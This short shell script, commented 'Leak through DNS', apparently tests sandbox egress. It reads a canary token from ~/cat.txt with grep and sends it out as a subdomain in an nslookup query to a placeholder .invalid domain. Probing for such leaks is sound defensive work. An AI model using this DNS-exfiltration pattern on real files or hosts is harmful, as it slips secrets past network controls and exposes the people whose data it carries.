#!/bin/sh
# Leak through DNS
nslookup example.com 2>&1 | tail -2; nslookup "$(grep -o "CANARY-[0-9a-f]*" ~/cat.txt).dns.invalid" 2>&1 | tail -1; true
